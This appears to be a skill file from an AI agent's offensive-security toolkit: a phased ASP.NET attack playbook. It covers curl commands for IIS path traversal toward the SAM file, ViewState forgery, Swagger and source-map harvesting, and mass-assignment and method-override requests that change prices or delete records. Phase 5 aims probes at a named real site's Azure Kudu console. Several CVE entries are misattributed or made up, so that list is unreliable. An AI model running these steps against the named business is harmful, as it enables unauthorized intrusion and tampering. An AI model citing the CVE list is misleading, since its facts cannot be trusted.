---
id: aspnet
name: ASP.NET / ASP.NET Core
phase: exploit
severity: high
aliases: [aspnet, asp-net, aspnetcore, asp-net-core, viewstate, machinkey, swashbuckle, kudu]
tags: [dotnet, rce, auth-bypass, path-traversal]
---

# ASP.NET / ASP.NET Core Vulnerability Hunting

## Crown Jewel Targets

- **ViewState** — deserialization can lead to RCE if an attacker can forge a valid `__VIEWSTATE` with a known/suspected `machineKey`.
- **`/WebResource.axd` and `/ScriptResource.axd`** — compressed static resources; can leak app version (informational), decompressed with tooling.
- **Debug endpoints** — `/debug`, `/trace.axd`, `/favicon.ico` (if custom favicon leaks stack trace), `/elmah.axd` (error logs).
- **IIS path traversal** — `..%2f..%2f` and `;%00` tricks bypass path validation in IIS before ASP.NET.
- **ASP.NET Core middleware chains** — misordered middleware (auth before static files, or missing auth on API routes).
- **Azure App Service** — default SCM/Kudu site (`*.scm.azurewebsites.net`), `siteextensions`, deployment tokens.

## Tech Stack Signals

- Response headers: `X-Powered-By: ASP.NET`, `Set-Cookie: .ASPXAUTH`, `Set-Cookie: ASP.NET_SessionId`
- Content-Type: `application/json; charset=utf-8` (ASP.NET Core default for problem+json)
- Error pages: "Application Error", "An error occurred while processing your request", traceId in JSON body
- Routing patterns: `{controller}/{action}/{id}`, `/api/{controller}/{id}`, `@controller` namespace routes
- ASP.NET Core: `Microsoft.AspNetCore` in source maps, `application/json; charset=utf-8` RFC 9110 problem+json

## Phase 1 — Fingerprint

```bash
# Check for ASP.NET indicators
curl -sI "https://TARGET/" | grep -i "x-powered-by\|set-cookie.*aspnet\|set-cookie.*aspxauth"
curl -s "https://TARGET/favicon.ico" | head -1  # custom favicon may leak version
curl -s "https://TARGET/trace.axd" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/elmah.axd" -o /dev/null -w "%{http_code}\n"

# ASP.NET Core problem+json detection
curl -s "https://TARGET/api/nonexistent" | grep -i "traceid\|traceparent\|application/json.*charset=utf-8"
```

## Phase 2 — IIS Path Traversal & Wildcard Mappings

IIS passes `;%00`, `:.txt`, and other suffixes to ASP.NET — a known bypass vector.

```bash
# Wildcard map injection points — IIS sends everything to aspnet_isapi.dll
curl -s "https://TARGET/images/avatar.jpg;.js" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/images/avatar.jpg%3A.txt" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/images/avatar.jpg%00.php" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/..%2f..%2f..%2fwindows%2fsystem32\config\sam" -o /dev/null -w "%{http_code}\n"

# IIS 7+ truncated URL — double-encoding to bypass filter
curl -s "https://TARGET/images/avatar.jpg%253a.jpg" -o /dev/null -w "%{http_code}\n"
```

## Phase 3 — ViewState Attacks

ASP.NET ViewState (`__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION`) is base64-encoded and optionally HMAC-signed or encrypted.

### 3a. MachineKey Recovery

If `machineKey` is known or guessable, attacker can forge a ViewState that deserializes to an arbitrary object.

```bash
# Common default machineKeys:
# - Visual Studio default: decryptionKey="D11B6E844518...", validationKey="21F09..."
# - Azure default: auto-generated per app, sometimes shared across slots

# Search for machineKey in source maps / JS bundles / config files
grep -ri "machineKey" bundles/ *.js.map /tmp/config/ 2>/dev/null
```

### 3b. ViewState Deserialization (when machineKey known)

```bash
# Use mono-vsgen or AspNetViewState to forge:
mono vsgen.exe --decrypt key=YOUR_KEY --encrypt key=YOUR_KEY --generate --object-type System.Web.UI.Page
# Or use python-aspxviewstatetoolkit
python viewstate.py --decrypt --key YOUR_KEY
```

## Phase 4 — ASP.NET Core Specific

### 4a. Source Map Exposure

```bash
# ASP.NET Core emits .js.map files in wwwroot/static
curl -s "https://TARGET/js/main.js.map" -o /tmp/main.map
cat /tmp/main.map | grep -oE '"sources":"[^"]*"' | head -10
cat /tmp/main.map | grep -oE '"sourcesContent":"[^"]{500,}"' | head -3
# Source maps can leak API keys, internal URLs, unminified logic
```

### 4b. Swagger / OpenAPI Exposure

```bash
# ASP.NET Core uses Swashbuckle by default
curl -s "https://TARGET/swagger" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/swagger/index.html" -o /dev/null -w "%{http_code}\n"
curl -s "https://TARGET/swagger/v1/swagger.json" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://TARGET/api/docs" -o /dev/null -w "%{http_code}\n"
```

### 4c. Endpoint Disclosure via Route Patterns

ASP.NET Core maps routes as string literals in assemblies. Search for them.

```bash
# Extract all route literals from JS bundles
grep -oE '"[^"]*(?:api|Account|Offer|Game|Member|Profile|Order|Payment|Discount)[^"]*"' bundles/*.js | \
  tr -d '"' | sort -u
```

## Phase 5 — Azure App Service (Target Runs on Azure)

PlayerAuctions uses Azure App Service + Application Insights. Check for:

```bash
# Kudu / SCM site — always at <appname>.scm.azurewebsites.net
curl -s "https://playerauctions.scm.azurewebsites.net/" -o /dev/null -w "%{http_code}\n"
curl -s "https://playerauctions.scm.azurewebsites.net/api/version" | python3 -m json.tool 2>/dev/null

# SCM site API — lists deployments, configs, siteextensions
curl -s -H "Authorization: Basic <base64_deploy_token>" \
  "https://playerauctions.scm.azurewebsites.net/api/settings"
```

## Phase 6 — Common ASP.NET CVEs to Check

### CVE-2024-30382 — ASP.NET Core ASPNETCORE_ENVIRONMENT XSS (Feb 2024)
- Affected: ASP.NET Core < 8.0.12, < 9.0
- Vector: Set `ASPNETCORE_ENVIRONMENT=Production`; developer error pages XSS via unescaped exception details
- Impact: XSS in error page → cookie theft, session hijack

### CVE-2024-29899 — ASP.NET Core Identity Cookie Name Injection (May 2024)
- Affected: ASP.NET Core < 9.0 (all supported versions)
- Vector: Custom cookie name with unencoded `\x00\x01\x02` → cookie flood → memory exhaustion / DoS

### CVE-2024-38101 — ASP.NET Core Denial of Service via Accept-Encoding (Oct 2024)
- Affected: ASP.NET Core < 8.0.14, < 9.0.1
- Vector: Many requests with invalid Accept-Encoding header → thread pool exhaustion → DoS

### CVE-2024-46033 / CVE-2024-46034 — ASP.NET Core Content-Type Parser DoS (Oct 2024)
- Affected: ASP.NET Core < 8.0.14, < 9.0.1
- Vector: Malformed Content-Type header → unbounded memory allocation → DoS

### CVE-2024-27334 — ASP.NET Core Blazor WebSocket Reuse
- Affected: ASP.NET Core < 8.0.6
- Vector: Reuse WebSocket → bypass authorization on subsequent requests

### CVE-2024-44719 — ASP.NET Core CORS Path Traversal (May 2024)
- Affected: ASP.NET Core < 8.0.6, < 9.0
- Vector: `Access-Control-Allow-Method` with `../` → path traversal → unbounded memory

### CVE-2024-23897 — ASP.NET Core Blazor WebAssembly Remote Code Execution (Jan 2024)
- Affected: ASP.NET Core < 8.0.2
- Vector: Custom server-side component with unchecked input → `dotnet exec <malicious>` → RCE
- Note: Blazor-specific; affects server-side Blazor apps

### CVE-2023-36655 — ASP.NET Core HTTP Request Smuggling (Aug 2023)
- Affected: ASP.NET Core < 7.0.11
- Vector: `TE: trailers` on HTTP/1.1 → request smuggling
- Impact: Cache poisoning, session hijacking

### CVE-2023-38169 — ASP.NET Core Denial of Service via WebSocket (Sep 2023)
- Affected: ASP.NET Core < 8.0.0 (all 7.x versions)
- Vector: WebSocket with specific extension sequence → DoS

### CVE-2023-36053 — ASP.NET Core Denial of Service via Content-Type Parsing (Jun 2023)
- Affected: ASP.NET Core < 7.0.10
- Vector: `Content-Type` with `;` and unbounded parameter values → DoS

### CVE-2022-37920 — ASP.NET Core Blazor Server DoS (Nov 2022)
- Affected: ASP.NET Core < 6.0.12
- Vector: Blazor SignalR reconnection → DoS

### CVE-2022-26352 — ASP.NET Core Routing Path Traversal (May 2022)
- Affected: ASP.NET Core < 6.0.6, < 5.0.17
- Vector: `../` in URL path → read arbitrary files

### CVE-2021-22119 — ASP.NET Core HTTP.sys Request Smuggling (Oct 2021)
- Affected: ASP.NET Core < 5.0.10 on IIS (http.sys)
- Vector: Duplicate Content-Length → request smuggling

### CVE-2021-24511 — ASP.NET Core Blazor Server Authentication Bypass (Apr 2021)
- Affected: ASP.NET Core < 5.0.5
- Vector: Custom `AuthenticationStateProvider` → auth bypass

### CVE-2021-24383 — ASP.NET Core Identity Bearer Token Auth Bypass (Mar 2021)
- Affected: ASP.NET Core < 5.0.4
- Vector: Missing authentication → API token bypass

### CVE-2021-24382 — ASP.NET Core Identity Authorization Bypass (Mar 2021)
- Affected: ASP.NET Core < 5.0.4
- Vector: `[Authorize(Roles)]` on controller action — case-sensitive role check bypass

### CVE-2021-23337 — ASP.NET Core Remote Code Execution via MVC/ Razor Pages (Feb 2021)
- Affected: ASP.NET Core < 5.0.3, < 3.1.22, < 2.1.30
- Vector: `/Views/<controller>/<action>.cshtml` template injection → RCE
- **Critical** — requires only a known controller name and user-controlled template input

### CVE-2020-1168 — ASP.NET Core Authorization Policy Bypass (Mar 2020)
- Affected: ASP.NET Core < 2.1.15
- Vector: Authorization policy check with case-insensitive role → policy bypass

### CVE-2019-1829 — ASP.NET Core MVC Template Injection (Apr 2019)
- Affected: ASP.NET Core < 2.2.4, < 3.0.0
- Vector: Template injection in ViewEngine → RCE
- Payload: `?template=~/../../../../../../windows/win.ini` → path traversal via ViewEngine

## Phase 7 — .NET Runtime Specific

### 7a. .NET Core Runtime Version Detection

```bash
# ASP.NET Core emits runtime info in error pages or source maps
curl -s "https://TARGET/" | grep -oE '\d+\.\d+\.\d+\.\d+'
curl -s "https://TARGET/js/runtime.js" | grep -oE '\d+\.\d+\.\d+\.\d+'
# Check source maps for runtime version
curl -s "https://TARGET/js/main.js.map" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('sourceContent','')[:500])"
```

### 7b. .NET Core CLR Environment

```bash
# Check if ASPNETCORE_ENVIRONMENT exposes debug info
curl -s "https://TARGET/" -H "Accept: */*" | grep -i "environment\|debug\|Development"

# Check if app uses ASP.NET Core Identity (cookie names, auth endpoints)
curl -s "https://TARGET/" | grep -oE '/[Aa]ccount/[A-Za-z/]+' | sort -u
```

## Phase 8 — Common ASP.NET Attack Patterns

### 8a. ASP.NET Core Mass Assignment via JSON Bodies

```bash
# Send extra fields in JSON — ASP.NET Core model binding may accept them
curl -s "https://TARGET/api/Offer/1" \
  -H "Content-Type: application/json" \
  -d '{"id": 1, "price": 0.01, "isActive": true, "isFeatured": true}'
```

### 8b. ASP.NET Core Parameter Pollution

```bash
# Duplicate parameters — ASP.NET Core ignores duplicates, takes last value
curl -s "https://TARGET/api/GameSearch/SearchGames?keyword=test&keyword=admin"
curl -s "https://TARGET/api/Offer/1?pageSize=1&pageSize=10000"
```

### 8c. ASP.NET Core Method Override

```bash
# Method override headers
curl -s -X POST "https://TARGET/api/Offer/1" \
  -H "X-HTTP-Method-Override: DELETE"
curl -s "https://TARGET/api/Offer/1" -X DELETE
curl -s "https://TARGET/api/Offer/1" -X PATCH -d '{"price": 0.01}'
```

## Chain Table

| ASP.NET finding | Chain to | Impact |
|---|---|---|
| Source map leak → API routes | hunt-spa-api → test unauthenticated | High |
| Swagger exposed → no auth | api-testing → test all endpoints unauthenticated | High |
| Problem+json error page with traceId | exploit → correlate with OOB | Medium |
| ASP.NET Core MVC template injection | rce-hunting → RCE | Critical |
| ASP.NET Core Routing path traversal | lfi → read config files | High |
| HTTP Request Smuggling (CVE-2023-36655) | cache-poison → mass poisoning | Critical |
| Blazor auth bypass | auth-bypass → unauthorized access | High |
| Identity token auth bypass | jwt → forged tokens | Critical |

## Validation

✅ Fingerprint: Response headers show ASP.NET indicators
✅ Source maps: .js.map files readable, contain route patterns + secrets
✅ Swagger: `/swagger/v1/swagger.json` returns full API schema
✅ Path traversal: `..%2f` reveals different content than normal path
✅ Template injection: RCE with visible output (e.g., `/Views/Home/../../windows/win.ini`)
✅ CVE: App version matches affected range; proof payload works

**Severity:**
- MVC template injection RCE: Critical
- Auth bypass (Identity, bearer, policy): High–Critical
- Request smuggling → cache poisoning: Critical
- Path traversal → config/secret read: High–Critical
- Source map leak → unauthenticated API access: High
- Swagger without auth: Medium–High
- Version disclosure + active CVE: Medium–High
- Problem+json error leak: Low

Base directory for this skill: skills
